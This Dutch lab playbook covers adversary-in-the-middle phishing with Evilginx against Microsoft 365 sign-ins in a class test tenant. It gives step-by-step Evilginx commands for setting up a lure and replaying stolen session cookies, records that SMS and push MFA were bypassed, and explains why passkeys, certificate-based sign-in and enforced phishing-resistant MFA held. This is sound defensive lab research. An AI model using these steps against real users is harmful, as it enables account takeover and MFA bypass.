---
title: "PB-21 AiTM: sessiecookie stelen met Evilginx"
nav_order: 21
parent: "Playbooks"
---

# PB-21 AiTM: sessiecookie stelen met Evilginx

| | |
|---|---|
| **Pad** | A — AiTM via de browser |
| **Doel** | De sessiecookie onderscheppen na een geldige aanmelding en zo MFA omzeilen; daarna de cookie afspelen in een schone browser |
| **Tooling** | Evilginx 3.3.0 (gebouwd vanuit de broncode) in `-developer`-modus; phishlet `o365` van An0nUD4Y; een cookie-editor in de browser van de aanvaller |
| **Waar** | Kali attacker-VM (aanval) en Windows 11 victim-VM (slachtoffer) |
| **Status** | Getest — geslaagd tegen SMS en push; mislukt tegen de passkey, tegen CBA en met afgedwongen phishing-resistente MFA |
| **Verdediging** | [Verdediging, sectie 8.7]({{ '/verdediging/' | relative_url }}) |

## Startcondities

- **Tenant:** `aplab.be`, de gedeelde klastenant; testaccounts met prefix 12.
- **Testgroep `12-MFA4-PadA`**, uitgesloten van de tenant-brede CBA-eis. Zonder die uitsluiting breekt de flow op `certauth` vóór de zwakke methode bereikt wordt.
- **Eén MFA-methode per account:** `12-leerling-01` = SMS, `12-leerling-02` = Authenticator-push, `12-leerling-03` = passkey.
- **Voor push:** een aparte Conditional Access-policy op de testgroep (Require MFA, Sign-in frequency = Every time), om "previously satisfied" te vermijden.
- **Certificaat:** Evilginx draait in `-developer`-modus en maakt zijn eigen CA aan (`/root/.evilginx/crt/ca.crt`). Die is geïmporteerd in de Trusted Root van de victim (Local Machine), waarna Edge volledig herstart is. Het traject met DuckDNS en Let's Encrypt is niet nodig.
- **Victim:** Windows 11, Edge, niet Entra-joined, geen account aangemeld in Windows.

De test met afgedwongen phishing-resistente MFA dateert van 03/12/2026 (zichtbaar in de opname). De datum van de andere tests is niet vastgelegd.

## Uitvoering

**1. Evilginx starten**, vanuit de eigen build en als root omdat poort 443 nodig is:

```bash
cd ~/evilginx2
sudo ./build/evilginx -p ./phishlets -developer
```

**2. Configureren** in de console van Evilginx. Vervang `<KALI-IP>` door het NAT-adres van de attacker-VM:

```
config domain mfa4.duckdns.org
config ipv4 external <KALI-IP>
config autocert off
```

**3. Phishlet koppelen en aanzetten:**

```
phishlets hostname o365 mfa4.duckdns.org
phishlets enable o365
blacklist off
```

**4. De victim naar Kali sturen.** Op de victim, als beheerder, in `C:\Windows\System32\drivers\etc\hosts`:

```
<KALI-IP> login.mfa4.duckdns.org
<KALI-IP> www.mfa4.duckdns.org
```

Daarna `ipconfig /flushdns`.

**5. Lure aanmaken:**

```
lures create o365
lures get-url 0
```

**6. De aanval.** Open op de victim de volledige lure-URL in een vers incognitovenster, meld aan met het testaccount en voltooi de MFA-stap.

**7. De sessie ophalen**, terug in de console:

```
sessions
sessions <id>
```

Kopieer het volledige cookieblok, van `[{` tot `}]`.

**8. Afspelen.** In een schone browser: ga naar `https://login.microsoftonline.com` zonder aan te melden, open de cookie-editor, wis alles, importeer het blok en ga naar `office.com`.

## Resultaat

| Test | Account | Resultaat | Bewijs |
|---|---|---|---|
| SMS | `12-leerling-01` | **Geslaagd**: aangemeld in de schone browser zonder wachtwoord en zonder MFA | `SMS Pad A.mp4` |
| Authenticator-push | `12-leerling-02` | **Geslaagd**: hetzelfde eindresultaat | `Push Pad A.mp4` |
| Passkey | `12-leerling-03` | **Mislukt**: de flow bleef hangen op de WebAuthn-stap (`/methods/fido/`); geen sessie in `sessions` | `Passkeys Pad A.mp4` |
| CBA (tenant-breed) | — | **Mislukt**: de flow liep via `certauth.login.microsoftonline.com` en brak daar, met `ERR_CERT_AUTHORITY_INVALID` en "Web Page Blocked" op de victim | `CBA Pad A.mp4` |
| Phishing-resistente MFA afgedwongen | `12-leerling-02`, met SMS en push als zwakke methoden | **Geblokkeerd**: geen bruikbare sessie | `Phishing resistant Pad A.mp4` |

Bij de geslaagde aanval tegen SMS toonde de console:

```
[+++] [0] Username: [12-leerling-01@aplab.be]
[+++] [0] Password: [<weggelaten>]
[+++] [0] all authorization tokens intercepted!
```

**Phishing-resistente MFA afgedwongen.** Voor deze test stond op het testaccount een Conditional Access-policy met Grant: Require authentication strength "Phishing-resistant MFA". Het account had daarnaast ook SMS en push. De aanval is herhaald en geblokkeerd:

- Microsoft bood de zwakke methoden niet eens aan. Na de gebruikersnaam verscheen "Bevestig uw identiteit: uw organisatie vereist extra aanmeldingsmethoden voor toegang tot deze resource", met als enige keuze "Gezicht, vingerafdruk, pincode of beveiligingssleutel".
- Op dat scherm stond de browser niet meer op het domein van de proxy, maar op `login.microsoft.com` (pad `/common/fido/get`). De stap met de sleutel loopt dus rechtstreeks met Microsoft en niet via Evilginx.
- De passkey-stap kwam via de proxy niet tot een einde.
- Er is geen bruikbare sessie onderschept: na het importeren van de cookies in een schone browser bleef het aanmeldscherm staan.

**"Captured" betekent niet "bruikbaar".** Evilginx meldde ook bij deze poging dat er tokens buitgemaakt waren. Die sessie was onbruikbaar, omdat de authenticatie nooit voltooid is. De phishlet van An0nUD4Y grijpt alle cookies via een reguliere expressie; een melding in de console zegt dus niet dat er een geldige sessie is. Het bewijs van een geslaagde aanval is de cookie-replay in de schone browser, niet de melding.

## Waarom

- **SMS en push vallen** omdat de onderschepte sessiecookie een bearer-token is: ze wordt ná de MFA-stap uitgegeven en is overal bruikbaar. Welke methode eraan voorafging, doet er in dit proxy-scenario niet toe.
- **De passkey houdt stand** omdat de WebAuthn-assertion gebonden is aan de echte origin (`login.microsoftonline.com`). Via het domein van de proxy geeft de browser geen geldige assertion.
- **CBA houdt stand** omdat het clientcertificaat in een mTLS-verbinding zit die de proxy niet kan nabootsen of doorgeven.
- **De policy sluit de terugval.** Met de authentication strength blijven alleen phishing-resistente methoden over. De proxy kan het slachtoffer niet meer naar SMS of push sturen.

## Wat niet lukte

- De aanvallen tegen de passkey en tegen CBA konden niet slagen. Dat is het verwachte gedrag van phishing-resistente MFA, geen fout in de opstelling.
- De eerste phishlet (o365 van jamescullum) liep vast na de gebruikersnaam; de versie van An0nUD4Y werkt. Die repository is intussen door GitHub offline gehaald (valkuil 24).
- Software-OTP en hardware-OTP zijn niet getest.

## Bewijs

De video's staan op de pagina [Demo's]({{ '/demos/' | relative_url }}); de screenshots staan bij [Pad A]({{ '/paden/pad-a/' | relative_url }}) als figuren A.1 tot A.5.

| Wat | Bestand |
|---|---|
| AiTM tegen SMS | `SMS Pad A.mp4` |
| AiTM tegen push | `Push Pad A.mp4` |
| AiTM tegen een passkey | `Passkeys Pad A.mp4` |
| AiTM tegen CBA | `CBA Pad A.mp4` |
| Valkuil "previously satisfied" | `Push Pad A (Remembered MFA).mp4` |
| AiTM met afgedwongen phishing-resistente MFA | `Phishing resistant Pad A.mp4` |

{: .todo }
> Nog toe te voegen: screenshots van de console (de regel `all authorization tokens intercepted!` en de uitvoer van `sessions <id>`, met de tokens onleesbaar gemaakt), en de naam van de policy in de test met phishing-resistente MFA. Pad A levert nog een bijgewerkte versie van de demo's aan.
